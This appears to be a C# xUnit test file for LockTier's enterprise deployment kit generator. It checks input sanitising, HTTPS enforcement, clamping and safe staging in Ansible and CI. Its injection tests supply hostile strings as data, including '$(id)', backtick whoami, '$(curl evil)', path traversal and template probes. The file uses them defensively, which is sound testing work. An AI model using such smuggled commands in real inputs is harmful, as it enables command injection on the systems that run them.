// SPDX-License-Identifier: GPL-3.0-or-later
using System.Text.Json;
using LockTier.Presentation;
using Xunit;

namespace LockTier.Presentation.Tests;

public sealed class EnterpriseDeploymentKitHardeningTests
{
    private static DeploymentKitOptions Make(
        string preset = "Strict Air-Gapped",
        string fleet = "https://fleet.company.internal:8443",
        int denials = 5,
        IReadOnlyList<string>? packs = null) =>
        new(
            Preset: preset,
            FleetEndpoint: fleet,
            LockFirewallOn: true,
            LockPrivacyDnsOn: true,
            ForceStrictOffline: true,
            ForceOutboundPiiDlp: true,
            ForceInboundPiiDlp: true,
            EnforceApprovedMcpOnly: true,
            CircuitBreakerMaxDenials: denials,
            ActiveDlpPacks: packs ?? ["engineering"]);

    [Fact]
    public void Deployment_kit_only_exports_known_canonical_dlp_pack_ids()
    {
        var kit = EnterpriseDeploymentKitGenerator.Generate(Make(
            packs: ["Web3-Treasury", "ENGINEERING", "engineering", "../escape", "$(id)", "unknown-pack", "finance-pci\n| Closed |", "engineering\u202Eevil"]));

        using var doc = JsonDocument.Parse(kit.ManagedPolicyJson);
        var exported = doc.RootElement.GetProperty("activeDlpPacks").EnumerateArray().Select(e => e.GetString() ?? string.Empty).ToArray();
        Assert.Equal(["web3-treasury", "engineering"], exported);
    }

    [Fact]
    public void Deployment_kit_rejects_plaintext_http_and_accepts_https_fleet_endpoints()
    {
        var insecure = EnterpriseDeploymentKitGenerator.Generate(Make(fleet: "http://fleet.company.internal:8443"));
        using (var doc = JsonDocument.Parse(insecure.ManagedPolicyJson))
        {
            Assert.Equal("https://fleet.company.internal:8443", doc.RootElement.GetProperty("fleetEndpoint").GetString());
        }

        Assert.DoesNotContain("http://fleet.company.internal", insecure.FleetDockerCompose, StringComparison.Ordinal);

        var secure = EnterpriseDeploymentKitGenerator.Generate(Make(fleet: "https://fleet.example.test:8443"));
        using (var doc = JsonDocument.Parse(secure.ManagedPolicyJson))
        {
            Assert.Equal("https://fleet.example.test:8443", doc.RootElement.GetProperty("fleetEndpoint").GetString());
        }
    }

    [Fact]
    public void Deployment_kit_injection_payloads_do_not_escape_json_or_reach_scripts()
    {
        string[] payloads =
        [
            "https://ok.example\"; $(id)",
            "https://ok.example/`id`",
            "https://ok.example\n$(id)",
            "Strict Air-Gapped\n$(id)",
            "`whoami`; & calc",
            "{{ 7*7 }}",
            "engineering\n| Closed |",
            "$(curl evil)",
        ];
        foreach (var payload in payloads)
        {
            var kit = EnterpriseDeploymentKitGenerator.Generate(Make(preset: payload, fleet: payload, packs: ["engineering", payload]));
            using var doc = JsonDocument.Parse(kit.ManagedPolicyJson);
            Assert.Equal("https://fleet.company.internal:8443", doc.RootElement.GetProperty("fleetEndpoint").GetString());
            Assert.Equal(["engineering"], doc.RootElement.GetProperty("activeDlpPacks").EnumerateArray().Select(e => e.GetString() ?? string.Empty).ToArray());
            foreach (var artifact in new[]
                     {
                         kit.IntunePowerShellScript,
                         kit.JamfBashScript,
                         kit.LinuxAnsiblePlaybook,
                         kit.FleetDockerCompose,
                         kit.GitHubActionsCiYaml,
                     })
            {
                Assert.DoesNotContain("$(id)", artifact, StringComparison.Ordinal);
                Assert.DoesNotContain("`whoami`", artifact, StringComparison.Ordinal);
                Assert.DoesNotContain("$(curl evil)", artifact, StringComparison.Ordinal);
            }
        }
    }

    [Fact]
    public void Deployment_kit_clamps_circuit_breaker_max_denials()
    {
        foreach (var (input, expected) in new[] { (int.MinValue, 1), (-1, 1), (0, 1), (1, 1), (42, 42), (100, 100), (101, 100), (int.MaxValue, 100) })
        {
            var kit = EnterpriseDeploymentKitGenerator.Generate(Make(denials: input));
            using var doc = JsonDocument.Parse(kit.ManagedPolicyJson);
            Assert.Equal(expected, doc.RootElement.GetProperty("circuitBreakerMaxDenials").GetInt32());
        }
    }

    [Fact]
    public void Deployment_kit_ansible_stages_deb_in_root_owned_directory_with_checksum()
    {
        var kit = EnterpriseDeploymentKitGenerator.Generate(Make());

        Assert.DoesNotContain("deb: /tmp/locktier-firewall_amd64.deb", kit.LinuxAnsiblePlaybook, StringComparison.Ordinal);
        Assert.DoesNotContain("/tmp/locktier", kit.LinuxAnsiblePlaybook, StringComparison.Ordinal);
        Assert.Contains("path: /var/lib/locktier-staging", kit.LinuxAnsiblePlaybook, StringComparison.Ordinal);
        Assert.Contains("owner: root", kit.LinuxAnsiblePlaybook, StringComparison.Ordinal);
        Assert.Contains("mode: '0700'", kit.LinuxAnsiblePlaybook, StringComparison.Ordinal);
        Assert.Contains("checksum: \"sha256:{{ locktier_firewall_deb_sha256 }}\"", kit.LinuxAnsiblePlaybook, StringComparison.Ordinal);
        Assert.Contains("deb: \"{{ locktier_deb_staged.dest }}\"", kit.LinuxAnsiblePlaybook, StringComparison.Ordinal);
    }

    [Fact]
    public void Deployment_kit_ci_and_docker_avoid_remote_pipe_and_inline_bearer_token()
    {
        var kit = EnterpriseDeploymentKitGenerator.Generate(Make());

        Assert.DoesNotContain("curl -fsSL", kit.GitHubActionsCiYaml, StringComparison.Ordinal);
        Assert.DoesNotContain("| bash", kit.GitHubActionsCiYaml, StringComparison.Ordinal);
        Assert.DoesNotContain("raw.githubusercontent.com/OpenDKG/LockTier/main", kit.GitHubActionsCiYaml, StringComparison.Ordinal);
        Assert.Contains("gh release download", kit.GitHubActionsCiYaml, StringComparison.Ordinal);
        Assert.Contains("sha256sum --ignore-missing -c SHA256SUMS.txt", kit.GitHubActionsCiYaml, StringComparison.Ordinal);
        Assert.Contains("$GITHUB_PATH", kit.GitHubActionsCiYaml, StringComparison.Ordinal);
        Assert.Contains("LOCKTIER_VERSION: v1.3.0", kit.GitHubActionsCiYaml, StringComparison.Ordinal);
        Assert.Contains("locktier-cli-linux-x64.tar.gz", kit.GitHubActionsCiYaml, StringComparison.Ordinal);
        Assert.Contains("127.0.0.1:8443:8443", kit.FleetDockerCompose, StringComparison.Ordinal);
        Assert.Contains("--accept-risk --no-launch --enterprise", kit.IntunePowerShellScript, StringComparison.Ordinal);

        Assert.DoesNotContain("-e LOCKTIER_FLEET_TOKEN=", kit.FleetDockerCompose, StringComparison.Ordinal);
        Assert.Contains("--env-file ./locktier-fleet.env", kit.FleetDockerCompose, StringComparison.Ordinal);
    }
}
